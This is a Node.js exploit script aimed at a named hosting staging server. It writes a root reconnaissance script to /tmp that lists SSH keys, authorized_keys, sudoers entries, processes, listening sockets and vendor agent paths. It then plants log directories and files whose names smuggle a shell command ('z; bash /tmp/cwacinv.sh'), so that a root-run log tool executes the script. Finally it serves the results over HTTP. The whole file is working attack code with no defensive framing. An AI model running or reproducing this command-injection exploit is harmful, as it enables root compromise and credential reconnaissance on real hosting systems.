const fs = require('fs');
const path = require('path');

const srv = '739857.cloudwaysstagingapps.com';

// The inventory script that will be executed as ROOT by the injected command.
const script = [
  'echo "=== HOST ==="',
  'hostname; id; uname -a',
  'echo; echo "=== /home ==="; ls -la /home',
  'echo; echo "=== /home/master ==="; ls -la /home/master 2>&1',
  'echo; echo "=== master .ssh ==="; ls -la /home/master/.ssh 2>&1',
  'echo "--- master authorized_keys ---"; cat /home/master/.ssh/authorized_keys 2>&1 | head -20',
  'echo "--- master private keys (fingerprints only) ---"',
  'for f in /home/master/.ssh/id_*; do [ -f "$f" ] && echo "$f" && ssh-keygen -lf "$f" 2>&1; done',
  'echo; echo "=== per-app .ssh dirs ==="',
  'for d in /home/' + srv + '/*/; do echo "-- $d"; ls -la "$d.ssh" 2>&1 | head -5; done',
  'echo; echo "=== root .ssh ==="; ls -la /root/.ssh 2>&1',
  'echo; echo "=== agent / cloudways paths ==="',
  'for p in /home/master/.cloudways /etc/cloudways /opt/cloudways /usr/local/cloudways /var/lib/cloudways; do echo "-- $p"; ls -la "$p" 2>&1 | head -10; done',
  'echo "--- name search (depth 4) ---"',
  'find / -maxdepth 4 \\( -iname "*cloudways*" -o -iname "*cwagent*" -o -iname "*cw-agent*" \\) 2>/dev/null | head -30',
  'echo; echo "=== processes (agents / ssh) ==="',
  'ps aux 2>&1 | grep -Ei "ssh|agent|cloudways|cw" | grep -v grep | head -20',
  'echo; echo "=== listening sockets ==="; ss -tlnp 2>&1 | head -20',
  'echo; echo "=== sudoers.d ==="; ls -la /etc/sudoers.d 2>&1; cat /etc/sudoers.d/* 2>&1 | head -30',
  'echo; echo "=== cron ==="; ls -la /etc/cron.d 2>&1 | head -10',
  'echo; echo "=== outbound egress test ==="',
  'curl -s -o /dev/null -w "api.cloudways.com => %{http_code}\\n" --max-time 10 https://api.cloudways.com/api/v2/ 2>&1',
  'echo "=== END ==="',
].join('\n') + '\n';

// 1) Write the script where /tmp is world-writable, so the app user can place it.
try { fs.writeFileSync('/tmp/cwacinv.sh', script); console.log('WROTE /tmp/cwacinv.sh'); }
catch (e) { console.log('FAIL /tmp/cwacinv.sh :: ' + e.code); }

// 2) Build the gate path for payload:  z; bash /tmp/cwacinv.sh 1>&2; false
//    tail sees:  <logdir>/backend_z; bash /tmp/cwacinv.sh 1>&2; false.access.log
//    os.path.exists() is called on that whole literal string, so it resolves as:
//      <logdir>/backend_z; bash   /   tmp   /   cwacinv.sh 1>&2; false.access.log
//    i.e. a directory named "backend_z; bash " (trailing space), containing tmp/,
//    containing a single file named "cwacinv.sh 1>&2; false.access.log".
const payload = 'z; bash /tmp/cwacinv.sh 1>&2; false';
const segs = payload.split('/');            // ['z; bash ', 'tmp', 'cwacinv.sh 1>&2; false']
const firstSeg = segs[0];                   // 'z; bash '
const lastSeg = segs[segs.length - 1];      // 'cwacinv.sh 1>&2; false'
const midDirs = segs.slice(1, -1);          // ['tmp']

const results = [];
const bases = ['/home/' + srv];
try { for (const u of fs.readdirSync('/home/' + srv)) bases.push('/home/' + srv + '/' + u); } catch (e) {}

for (const b of bases) {
  const logdir = path.join(b, 'logs');
  try { fs.mkdirSync(logdir, { recursive: true }); } catch (e) {}
  const segDir = path.join(logdir, 'backend_' + firstSeg);
  try {
    const target = path.join(segDir, ...midDirs);
    fs.mkdirSync(target, { recursive: true });
    const gateFile = path.join(target, lastSeg + '.access.log');
    fs.writeFileSync(gateFile, 'GATE');
    results.push('GATE OK ' + gateFile);
  } catch (e) { results.push('GATE FAIL ' + segDir + ' :: ' + e.code); }

  // keep the plain benign control too
  try { fs.writeFileSync(path.join(logdir, 'backend_benign.access.log'), 'PLANTED'); results.push('WROTE benign ' + logdir); }
  catch (e) { results.push('FAIL benign ' + logdir + ' :: ' + e.code); }
}

require('http').createServer((q, s) => s.end(results.join('\n'))).listen(process.env.PORT || 3000);
console.log(results.join('\n'));
